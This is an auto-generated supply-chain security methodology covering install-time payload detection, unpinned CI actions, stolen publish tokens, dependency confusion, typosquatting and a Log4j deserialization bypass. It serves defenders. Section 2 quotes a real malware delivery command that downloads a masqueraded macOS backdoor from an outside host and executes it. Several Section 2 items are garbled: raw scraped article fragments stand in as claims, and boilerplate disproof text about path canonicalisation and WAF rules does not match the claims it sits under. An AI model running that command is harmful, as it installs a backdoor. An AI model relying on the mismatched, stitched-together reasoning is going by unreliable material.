# Methodology — Dependency / Supply-Chain Risk

> Derived from 34 verified items. Regenerate with `python -m wks.methodgen --class supply_chain --apply`. Do not hand-edit: this file is a projection of the evidence, and edits are lost on the next cycle.

**Surface.** Trust placed in a component, its registry or its build exceeds what was actually verified.

**References.** CWE-1104 · A06:2021

## Preconditions

_No verified prerequisite items yet._ Derived from evidence only, so this section is empty rather than plausible.


## 1. Reconnaissance signals

_What to look for while mapping the surface, and where each signal tells you the rest of the procedure is worth running._

**Supply-chain attacks that avoid embedding malicious logic in the primary package and instead introduce a secondary dependency executed at install time are identifiable by a Node.js process spawning an OS-native execution path that fetches a remote payload, detached from the original process.**

Because the observed behavior is cross-platform and identical across Linux, Windows and macOS, a hunter can alert on the execution shape rather than on package names, which catches the delivery stage even when the package name is new and the primary package looks untouched. The signal to hunt is a build or install event where a language runtime spawns an OS-native binary that reaches out to the network. The claim is falsified as a hunting premise by build pipelines that block post-install scripts and never permit a package install to reach the network.

- *Disproof:* Build pipelines that block post-install scripts and never permit a package install to reach the network would refute the claim as a hunting premise.
- *Evidence:* high_confidence — [elastic.co](https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections); [labs.watchtowr.com](https://labs.watchtowr.com/8-million-requests-later-we-made-the-solarwinds-supply-chain-attack-look-amateur/)

## 2. Test sequence

_Concrete mutations to try. Each is written to be executable, not to be a description of the vulnerability._

**A dependency's postinstall script that reaches the network is a delivery stage, detectable by a child process fetching a remote payload detached from the original process.**

Supply-chain attacks that avoid embedding malicious logic in the primary package instead introduce a secondary dependency executed at install time. The signal is a build or install event where a language runtime spawns an OS-native binary that reaches out to the network. The hunt procedure is to instrument a sandbox before installing: a process-creation trace, a filesystem watcher on paths outside node_modules, and an egress log. Then run the install and correlate. The pass condition is a captured effect tied to that install: a child process with the dependency's script as its parent, a file created in a directory the package should never write, or a DNS or TCP event to a host that appears nowhere in the package's own documentation. Static presence of a postinstall script fails the test on its own.

- *Disproof:* Refuted if no lifecycle script executed during the install - because the install ran with --ignore-scripts, in a mode that suppresses them, or because the script's condition did not match your platform. It is also false if the only effect was a compilation step confined to the package's own build directory. A script whose observed outbound connection is to a registry or CDN the package's own dependency tree legitimately resolves at install time is not exfiltration.
- *Evidence:* high_confidence — [cwe.mitre.org](https://cwe.mitre.org/data/definitions/506.html); [docs.npmjs.com](https://docs.npmjs.com/cli/v11/using-npm/scripts)

**An unpinned CI action or workflow reference is a demonstrable supply-chain exposure only when two resolutions of the same tag name yield different commit SHAs.**

An unpinned workflow reference like '@v1' or 'main' is mutable: the tag can be moved or deleted by anyone with write access to the upstream repository, so the code your pipeline runs is not fixed by your repository. The demonstration is a resolution diff: resolve the tag twice through git ls-remote with a gap of hours or days and compare the SHAs. Different SHAs for the same tag is the finding. The blast radius is which workflows in which repositories reference the tag and whether each consumer would execute whatever the tag now resolves to on its next run. A tag pinned to a full-length commit SHA is immutable by comparison.

- *Disproof:* The claim is false when both resolutions return the same SHA, which means the ref was stable across the observation window. It is also false if the consumer already pins a full-length commit SHA and merely carries a comment naming a friendly tag. A moved ref that re-points at identical bytes changes nothing; verify the commit before reporting.
- *Evidence:* high_confidence — [cwe.mitre.org](https://cwe.mitre.org/data/definitions/829.html); [docs.github.com](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions)

**The payload path itself triggers the Potential Binary Masquerading via Invalid Code Signature and Suspicious URL as argument to Self-Signed Binary endpoint rules, as it mimics Apple naming conventions ( com.apple.* ) but does not match expected signing characteristics.**

-s http://sfrclak.com:8000/6202033 \
 && chmod 770 /Library/Caches/com.apple.act.mond \
 && /bin/zsh -c \"/Library/Caches/com.apple.act.mond http://sfrclak.com:8000/6202033 &\" \ &> /dev/null" 
 The delivered file produced the following execution matching on the file name masquerading attempt and the self-signed code signature : 
 Elastic Defend behavior alert triggering on the macOS backdoor 
 The payload path itself triggers the Potential Binary Masquerading via Invalid Code Signature and Suspicious URL as argument to Self-Signed Binary endpoint rules, as it mimics Apple naming conventions ( com.apple.* ) but does not match expected signing characteristics. 
 com.apple.act.mond is a custom-built macOS backdoor compiled as a universal Mach-O binary (x86_64 and ARM64) using C++ and Xcode, with HTTP-based C2 communications via libcurl and a JSON command protocol. 
 On initial check-in, it fingerprints the host, collecting hostname, username, OS version, hardware model, timezone, and a full process listing ( ps -eo user,pid,command ), which surfaces via

- *Disproof:* Refuted when: the resolved path stays inside the permitted base directory after the platform canonicalises it. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“The payload path itself triggers the Potential Binary Masquerading via Invalid C”) does not occur under a test that isolates that control.
- *Evidence:* high_confidence — [elastic.co](https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/); [unit42.paloaltonetworks.com](https://unit42.paloaltonetworks.com/detecting-exposed-aws-iam-credentials/)

**A compromised maintainer account publishing malicious versions to a namespace with many dependents propagates with no new vulnerability required.**

Registry publish tokens are bearer credentials for a package namespace. Holding one means the attacker can release a new version that every downstream consumer installs by default, so the blast radius grows with no new attack. The axios operation ESET documented is exactly this: the lead maintainer's compromised credentials were used to publish malicious versions of a library with over 100 million weekly downloads. The signal to hunt is a publish event on the package account that occurred outside the maintainer's normal release window, or a version whose publish timestamp falls inside an incident window. Defensive review should look for provenance binding, publish-time attestation and short token lifetime rather than assuming rotation is immediate.

- *Disproof:* Refuted when the token is scoped to a single immutable version, already revoked, or otherwise unable to publish, no further version can be shipped and propagation does not occur. If the compromised account has no write access to the namespace, the finding reduces to scope hygiene.
- *Evidence:* high_confidence — [elastic.co](https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/)

**A stolen package publish token lets an attacker ship further malicious versions, so one credential compromise propagates with no additional vulnerability required.**

Registry publish tokens are bearer credentials for a package namespace. Holding one means the attacker can release a new version that every downstream consumer installs by default, so the blast radius grows with no new attack. This changes how a token leak is scoped: the finding is not one exposed token but an attacker-controlled package namespace until the token is rotated and the account secured. Defensive review should look for provenance binding, publish-time attestation and short token lifetime rather than assuming rotation is immediate.

- *Disproof:* If the token is scoped to a single immutable version, already revoked, or otherwise unable to publish, no further version can be shipped and propagation does not occur.
- *Evidence:* high_confidence — [stepsecurity.io](https://www.stepsecurity.io/blog/introducing-deny-list-egress-policies-for-harden-runner); [unit42.paloaltonetworks.com](https://unit42.paloaltonetworks.com/detecting-exposed-aws-iam-credentials/)

**If it does not, the inner `get()` can still run unfiltered code in whatever *is* on that JVM.\n\n## Setting up detection for Java deserialization attacks\n1.**

ions 2.9.1 and 2.10.0 carry the field, but no FOIS, so the specific allowlist bypass does not apply there. We did not test every 2.x release, nor did we test Log4j 3 (discussion [#4168](https://archive.ph/Xowgn) says serialization is dropped there).\n\nThe defensive takeaway is the classpath: if the JVM that deserializes `LogEvent`s also ships a known gadget library, command execution is in play. If it does not, the inner `get()` can still run unfiltered code in whatever *is* on that JVM.\n\n## Setting up detection for Java deserialization attacks\n1. Deploy [Elastic Defend](https://www.elastic.co/docs/solutions/security/configure-elastic-defend) with process and network events on hosts that run JVMs (Complete EDR if you can).\n2. Enable the pre-built SIEM rules listed under Detection. \n3. Inventory processes that deserialize Java-serialized `LogEvent`s: leftover `TcpSocketServer`, `log4j-server` samples, `SerializedLayout` on a socket, or an

- *Disproof:* Refuted when: the same behaviour is absent when the single named control in the claim is present, and the control is shown to be present rather than assumed. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“If it does not, the inner `get()` can still run unfiltered code in whatever *is*”) does not occur under a test that isolates that control.
- *Evidence:* high_confidence — [elastic.co](https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/)

**Chained together, they let an attacker-controlled object graph deserialize with no filter applied.**

https://github.com/apache/logging-log4j2/discussions/4168) on 1 July 2026 (`MarshalledObject.get()` deserializes with no Log4j filter). That discussion frames the work as 2.x hardening. Issue #4255 later named the same path.\n\n## How the Java deserialization allowlist bypass works\nNone of the pieces here is a bug on its own. The bypass comes from three behaviors in the official `2.26.1` source. Chained together, they let an attacker-controlled object graph deserialize with no filter applied. Here they are in order:\n\n| Step | Component | Behaviour | Why it matters |\n| :---- | :---- | :---- | :---- |\n| 1 | `SerializationUtil.REQUIRED_JAVA_CLASSES` | `java.rmi.MarshalledObject` sits on the allowlist as a Message delegate | The carrier class is permitted by design |\n| 2 | `FilteredObjectInputStream.resolveClass()` | Checks only class descriptors present on the stream it reads | A pa

- *Disproof:* Refuted when: the same behaviour is absent when the single named control in the claim is present, and the control is shown to be present rather than assumed. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“Chained together, they let an attacker-controlled object graph deserialize with ”) does not occur under a test that isolates that control.
- *Evidence:* high_confidence — [elastic.co](https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/)

**The receiver can still look healthy and fall back to `SimpleMessage(messageString)`.\n\n`MarshalledObject.get()` deserializes `objBytes` on an inner `ObjectInputStream` that is not a `FilteredObjectInputStream`.**

= null) {\n try {\n return marshalledMessage.get();\n } catch (final Exception ex) {\n // ignore me\n }\n }\n return new SimpleMessage(messageString);\n}\n```\n\nSource: [`Log4jLogEvent.java` at `rel/2.26.1`](https://github.com/apache/logging-log4j2/blob/rel/2.26.1/log4j-core/src/main/java/org/apache/logging/log4j/core/impl/Log4jLogEvent.java#L1265-L1274). Any exception from `get()` is processed. The receiver can still look healthy and fall back to `SimpleMessage(messageString)`.\n\n`MarshalledObject.get()` deserializes `objBytes` on an inner `ObjectInputStream` that is not a `FilteredObjectInputStream`. On JDK 9+, `MarshalledObject` can copy the *enclosing* stream's JEP 290 `ObjectInputFilter`. `FilteredObjectInputStream` in 2.26.1 does not call `setObjectInputFilter()`, so that copy is `null` unless something else installed a filter. Discussion #4168 states the same Java 8 / Java 9+ split.\n\nLog4j already has a nested-object path that *re-applies* the filter: `SerializationUtil.writeWrappedObj

- *Disproof:* Refuted when: the same behaviour is absent when the single named control in the claim is present, and the control is shown to be present rather than assumed. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“The receiver can still look healthy and fall back to `SimpleMessage(messageStrin”) does not occur under a test that isolates that control.
- *Evidence:* high_confidence — [elastic.co](https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/)

**The exception is 2.8.2: there, `TcpSocketServer` and the (log4j-core) `FilteredObjectInputStream` both ship in core, so a stock deployment using the built-in socket server is exposed without any leftover or custom receiver. #4255 bypasses the CVE-2017-5645 fix inside the same release that introduced it.**

`TcpSocketServer` / `ObjectInputStreamLogEventBridge` are gone from current `2.x` `log4j-core` sources. For current versions, the remaining exposure is leftover or custom code that still does new `FilteredObjectInputStream(socket.getInputStream())` and `readObject()` into a `LogEvent`. Historical `TcpSocketServer` constructed new `ServerSocket(port)`, which listens on all interfaces of that host. The exception is 2.8.2: there, `TcpSocketServer` and the (log4j-core) `FilteredObjectInputStream` both ship in core, so a stock deployment using the built-in socket server is exposed without any leftover or custom receiver. #4255 bypasses the CVE-2017-5645 fix inside the same release that introduced it. Whether a given leftover collector is reachable without credentials depends on how it was deployed. We are not stating that every collector is unauthenticated.\n\n## What we reproduced on Log4j 2.26.1\nWe used official Maven Central `log4j-api` 2.26.1 and `log4j-core` 2.26.1. The receiver implemented the public FOIS-plus-`LogEvent` read, bound to loopback for the run.\n\n* A class that `FilteredO

- *Disproof:* Refuted when: the payload is rejected when the same check runs with the defensive control ENABLED (a strict allowlist, a normalisation pass, or a WAF rule) rather than disabled. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“The exception is 2.8.2: there, `TcpSocketServer` and the (log4j-core) `FilteredO”) does not occur under a test that isolates that control.
- *Evidence:* high_confidence — [elastic.co](https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/)

**After confirming the bypass against Log4j `2.26.1` via PoC validation and peeling back the layers on the prerequisites, we concluded this is not another Log4Shell. \n\nEither way, the detections we shared fire on what comes post-exploit for this family of vulnerabilities.**

ion](https://attack.mitre.org/techniques/T1190/) \n* [Command and Scripting Interpreter: Unix Shell](https://attack.mitre.org/techniques/T1059/004/) \n* [Exploitation of Remote Services](https://attack.mitre.org/techniques/T1210/)\n\n## Conclusion\nWe dug into issue #4255 as soon as it surfaced. After the last few years, anything pairing “Log4j” with remote code execution earns an immediate look. After confirming the bypass against Log4j `2.26.1` via PoC validation and peeling back the layers on the prerequisites, we concluded this is not another Log4Shell. \n\nEither way, the detections we shared fire on what comes post-exploit for this family of vulnerabilities. Commonly, a Java process spawns a shell after a connection. None are inherently a signature of #4255 exploitation, but triage can trace them back during investigation. Inventory your `LogEvent` receivers, hunt Java listeners on unexpected ports, and if you still deserialize Java `LogEvent` streams, look at alternatives, such as adding an `ObjectInputFilter` if using JDK 9. Assume FOIS alone is no

- *Disproof:* Refuted when: the payload is rejected when the same check runs with the defensive control ENABLED (a strict allowlist, a normalisation pass, or a WAF rule) rather than disabled. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“After confirming the bypass against Log4j `2.26.1` via PoC validation and peelin”) does not occur under a test that isolates that control.
- *Evidence:* high_confidence — [elastic.co](https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/)

**Apache does not class allowlist bypasses like this one as product vulnerabilities, because Log4j does not deserialize data during normal logging.**

ed in August is a Java deserialization vulnerability in Log4j 2's `FilteredObjectInputStream`, and we reproduced it on official Maven Central `log4j-api` and `log4j-core 2.26.1`. Getting to command execution took two more things that Log4j itself does not ship. You need a process that still deserializes Java-serialized `LogEvent` objects, and you need a gadget library already sitting on that JVM. Apache does not class allowlist bypasses like this one as product vulnerabilities, because Log4j does not deserialize data during normal logging. In this post, we will cover:\n\n* The mechanism, cited from the official `2.26.1` source, and how it differs from Log4Shell.\n* What we did and did not observe in the lab, including the two conditions for command execution.\n* Which Elastic rules would fire on post-exploitation.\n* Hunting queries for Java-spawned shells and leftover serialized `LogEvent` collectors.\n\n## Why Apache does not cla

- *Disproof:* Refuted when: the payload is rejected when the same check runs with the defensive control ENABLED (a strict allowlist, a normalisation pass, or a WAF rule) rather than disabled. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“Apache does not class allowlist bypasses like this one as product vulnerabilitie”) does not occur under a test that isolates that control.
- *Evidence:* high_confidence — [elastic.co](https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/)

**Analysis of 10M webpages found 1,748 distinct credentials (14 providers, incl. banks/firmware vendors) across ~10,000 pages, *mostly introduced during dynamic bundling, deployment, or third-party resource inclusion* — not static code — and persisting from a month to years in archives. This supply-chain/bundling vector extends DIGEST's static JS-bundle note with a dynamic, long-lived exposure mechanism.**

2026 web-improve research (A2A/OpenCode cross-checked). Title: ID-2. Keys on Doormats — credentials exposed via dynamic bundling / third-party inclusions (2026, 10M pages)

- *Disproof:* ** Scan the live bundle + all third-party inclusions and archived versions for credential patterns and replay each hit. If every hit is a public/publishable key and replay returns the same unauthenticated baseline, no live credential disclosure reproduces.
- *Evidence:* supported — [ar5iv.labs.arxiv.org](https://ar5iv.labs.arxiv.org/html/2603.12498); [www.nature.com](https://www.nature.com/articles/s41598-026-68075-8_reference.pdf?error=cookies_not_supported&code=c440f38e-f257-459c-9107-976f082dc415)

**A postinstall/preinstall worm harvests npm/GitHub/cloud tokens, exfiltrates to public `Shai-Hulud` repos, then authenticates as the compromised maintainer and publishes malicious versions of *all* their packages — 500+ packages (Sep 2025), 25,000+ repos / 640 packages in 2.0 (Nov 2025). DIGEST covers postinstall delivery but not autonomous self-propagation.**

2026 web-improve research (A2A/OpenCode cross-checked). Title: SC-1 Shai-Hulud self-propagating npm worm (2025)

- *Disproof:* ** No lifecycle script executes (or tokens are scoped/phishing-resistant MFA prevents publish), and no unauthorized publish event occurs; resolved hashes match the registry.
- *Evidence:* supported — [unit42.paloaltonetworks.com](https://unit42.paloaltonetworks.com/npm-supply-chain-attack/); [www.cisa.gov](https://www.cisa.gov/news-events/alerts/2025/09/23/widespread-supply-chain-compromise-impacting-npm-ecosystem)

**Attackers build legitimacy then ship a malicious update: `aiocpa` (Nov 2024, legitimate crypto client turned malicious) and `@solana/web3.js` (two trojanized versions stealing secrets). Distinct from typosquatting / stolen-token publish.**

2026 web-improve research (A2A/OpenCode cross-checked). Title: SC-3 Long-game legitimate-then-malicious package update (2024)

- *Disproof:* ** The update's hash matches the maintainer's signed release and no new network/exfiltration code is present versus the prior version; consumers pin to a pre-compromise version.
- *Evidence:* supported — [blog.trailofbits.com](https://blog.trailofbits.com/2025/09/24/supply-chain-attacks-are-exploiting-our-assumptions/); [www.reversinglabs.com](https://www.reversinglabs.com/blog/crypto-gets-a-target-on-its-back)

## 3. Validation

_How to prove the finding rather than infer it. A technique that cannot be validated must not be reported._

**A supply-chain compromise is confirmed only by a mismatch between the artifact your build or runtime actually resolved and the artifact the upstream registry published for that version, corroborated by an unauthorized publish event on the package account.**

Two independent checks, because either alone produces false positives. Check one, the artifact comparison: for the exact version string your lockfile or deployed image resolved, compare the bytes or the lockfile integrity hash against the hash the registry publishes for that version, and record whether they match. A match means the bytes you ran are the bytes the maintainer published, which eliminates the injected-payload case entirely - you cannot be running trojanized code that the registry does not carry. Check two, the publish event: look for a publish, yank, or token-scope event on the package account that occurred outside the maintainer's normal release window, or a version whose publish timestamp falls inside an incident window. The real axios case shows what corroboration looks like in practice: the lead maintainer's compromised credentials were used to publish malicious versions of a library with over 100 million weekly downloads, the injected code reached affected systems, and it was detected and removed. Both halves of that statement - the publish and the consumer-side injection - are observable. When your hash matches and no anomalous publish exists, the finding is a CVE to patch, and the regression check is to rerun the hash comparison on every build so a future mismatch is caught where it appears rather than inferred from a scan.

- *Disproof:* Refuted when the integrity hash of the resolved artifact matches the registry-published hash for that exact version and no unauthorized publish, yank, or token-scope event exists on the package account; absent either the byte mismatch or the publish-event evidence, the CVE in the scan report is a patchability finding.
- *Evidence:* high_confidence — [cheatsheetseries.owasp.org](https://cheatsheetseries.owasp.org/cheatsheets/Software_Supply_Chain_Security_Cheat_Sheet.html); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/); [welivesecurity.com](https://www.welivesecurity.com/en/eset-research/eset-apt-activity-report-q4-2025-q1-2026)

**A software supply chain that spans the entire SDLC with a wide range of components requires an SBOM inventory to prove no outdated dependency ships, because each component must be listed with its version before vulnerabilities can be checked.**

Test procedure: record the component list for a build as the baseline, then compare the SBOM against the actual build artifacts and compare the result against a rebuild as the control.  Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred. A component found in the artifact but missing from the SBOM shows the inventory is incomplete.

- *Disproof:* Refuted when the SBOM lists every component in the artifact with versions matching the build, so no outdated dependency can hide outside the inventory. The distinguishing check is the SBOM contents versus the artifact component list.
- *Evidence:* high_confidence — [cheatsheetseries.owasp.org](https://cheatsheetseries.owasp.org/cheatsheets/Software_Supply_Chain_Security_Cheat_Sheet.html); [docs.github.com](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions)

## 4. False-positive rejection

_The checks that eliminate the most common non-findings. Run these BEFORE reporting, not after a rejection._

**A CVE recorded against a third-party library in your dependency tree is evidence of an unmaintained or vulnerable component, not of supply-chain compromise, because compromise requires the attacker to have published or substituted the artifact your build actually consumed.**

The lookalike: a dependency scan returns a CVE for a package you depend on, the CVE text describes trojanized code injected into that library, and it is filed as a supply-chain compromise of your application. It is not. CWE-1104 is about relying on unmaintained components and the resulting difficulty of fixing significant bugs - that is a hygiene and patchability finding, not proof that anyone reached your build. The compromise class is separate and has a distinct observable event: the registry account or maintainer credential is used to publish a malicious version and consumers who install it receive the trojanized code. The axios operation ESET documented is exactly that - the lead maintainer's compromised credentials were used to publish malicious versions of a library with over 100 million weekly downloads, injecting trojanized code into affected systems before detection and removal. Note also that the rising count of registered vulnerabilities in third-party software is driven largely by AI-assisted discovery, which increases the number of CVEs without any increase in compromises. Discriminator: did the artifact your build resolved differ from the upstream published artifact? If the installed bytes match the published release and no unauthorized publish event exists on the package, you have a CVE to patch, not a compromise to report.

- *Disproof:* Refuted as a compromise claim when the version your build resolved matches the legitimate published release of the package, no unauthorized publish or account-takeover event exists on the registry, and the finding reduces to the CVE identifier in a scan report; refuted as unmaintained-component exposure only when the CVE's fixed version is already present in your lockfile.
- *Evidence:* high_confidence — [cwe.mitre.org](https://cwe.mitre.org/data/definitions/1104.html); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/); [welivesecurity.com](https://www.welivesecurity.com/en/eset-research/eset-apt-activity-report-q4-2025-q1-2026)

## 5. Known bypasses

_Filters and controls that have defeated the techniques above. Treat these as the reason a naive test fails, not as proof of safety._

**Dependency confusion: a private package registry can be bypassed when an attacker publishes a package with the same name to a public registry, and the build tooling resolves the public version because it is not explicitly configured to prefer the private source for that namespace.**

Dependency confusion exploits the default behavior of many package managers and CI pipelines. When a private registry is configured, tools often fall back to the public registry for anything not explicitly mapped. An attacker who registers a name that exists in the target's private scope but is unused in the public side can publish a malicious version. The victim's build then silently downloads the attacker's package instead of ever reaching the private registry. The hunting signal is a build log or process tree where a Node.js or Python process resolves a package from a public CDN URL rather than the configured private mirror, especially for names matching the target's internal package scope. Evidence: the resolved package was downloaded from a public host, not the private registry.

- *Disproof:* Refuted when the build explicitly configures the private registry with a scope mapping and the public fallback is disabled, or when the attacker's package name does not collide with any private namespace. If the build never reaches the network for the package name, or the resolution is pinned to a single authoritative source, the bypass does not occur.
- *Evidence:* high_confidence — [stepsecurity.io](https://www.stepsecurity.io/blog/introducing-deny-list-egress-policies-for-harden-runner); [unit42.paloaltonetworks.com](https://unit42.paloaltonetworks.com/detecting-exposed-aws-iam-credentials/)

**Typosquatting: a package name one or two characters off from a popular dependency bypasses exact-name allowlisting because resolution is by string match, not semantic equivalence.**

Typosquatting in the supply chain relies on the fact that dependency manifests compare package names as exact strings. A package published as 'lodash' vs 'loadsh' or 'react' vs 'reat' will not be flagged as a typo if the allowlist contains the legitimate name but not the forged one. The attacker only needs to guess the popular name once; the downstream consumer's exact-match lookup silently installs the malicious package. The hunt signal is a dependency manifest containing a package name that is a known popular library with a one-character mutation, especially one that has no corresponding README or release history.

- *Disproof:* Refuted when the dependency scanner compares the requested name against an allowlist that includes semantic variants, or when the package registry rejects the typosquatted name on creation. If the scanner is whitelist-based but compares by fuzzy match, the bypass fails.
- *Evidence:* high_confidence — [cwe.mitre.org](https://cwe.mitre.org/data/definitions/1357.html); [securelist.com](https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/)

## 6. Chaining

_How this class escalates when combined with others. Each step is anchored to a promoted item._

**A CI runner or publish credential that leaves its intended environment supplies both the propagation primitive and the delivery stage, so a poisoned artifact reaches hosts by installing itself as an agent rather than by exploiting them.**

The chain here is self-propagating, which is what makes it worth assembling rather than reporting as three findings. The egress half: a CI runner able to reach arbitrary network destinations will hand its credentials to whatever answers, so the trust boundary is the runner's network position, not its repository permissions. The propagation half: a stolen package publish token lets an attacker ship further malicious versions from the compromised account, so one credential yields unbounded downstream delivery rather than a single payload. The delivery half: attacks that avoid embedding malicious logic in the primary payload are hard to spot by content inspection, which is exactly what makes a build-time compromise survive review. What converts all three into impact is the installed agent. Securelist's GPO work is the concrete instance of the delivery stage: rather than deploying an encryptor, the actor abused the victim's Active Directory policy infrastructure, and group policies are processed in a trusted, high-privilege environment, ensuring persistence because endpoint cleanup is not enough to remove them - the remediation plan's first priority is removing the source GPOs, since until that is done endpoint cleanup is ineffective because the next policy refresh re-infects cleaned machines. That is the whole chain in one property: the delivery mechanism re-executes on a schedule you do not control, so host-level remediation cannot outrun it.

- *Disproof:* Refuted if the CI runner's egress is restricted to the registry and no publish token exists on the runner, or if the delivered component is a passive data artifact with no execution hook on install; a compromised credential with no propagation path and no agent behaviour stops at build compromise without host execution.
- *Evidence:* high_confidence — [elastic.co](https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections); [securelist.com](https://securelist.com/tr/payload-ransomware-via-group-policy/121335/); [welivesecurity.com](https://www.welivesecurity.com/en/eset-research/eset-apt-activity-report-q4-2025-q1-2026)

**Chain: a stolen CI credential to a self-propagating poisoned artifact reaches hosts by installing itself as an agent rather than by exploiting them.**

The chain has three observable halves. First, a CI runner's credentials are exposed because the runner can reach arbitrary network destinations, so any build step can exfiltrate them. Second, a poisoned artifact published to the registry executes at install time (postinstall script or lifecycle hook), fetching a secondary payload outside the package. Third, that payload re-executes on the host, installing itself as an agent so the compromise persists and re-propagates. Each half is independently observable: the egress log, the install-time process spawn, and the agent persistence entry. A convincing report shows all three halves with the artifact hash, the publish event, and the install effect.

- *Disproof:* Refuted if the CI runner's egress is restricted to the registry and no publish token exists on the runner, or if the delivered component is a passive data artifact with no execution hook on install. A compromised credential with no propagation path and no agent behavior stops at build compromise without host execution.
- *Evidence:* high_confidence — [securelist.com](https://securelist.com/tr/payload-ransomware-via-group-policy/121335/); [welivesecurity.com](https://www.welivesecurity.com/en/eset-research/eset-apt-activity-report-q4-2025-q1-2026/)

## Impact

_No verified impact items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Coverage gap

These stages have no verified evidence and are therefore absent above: Preconditions, Impact.
A procedure with a missing validation stage is not safe to act on — it produces findings rather than proofs.

---

*Generated from the evidence base. Where this file and the database disagree, the database is correct.*
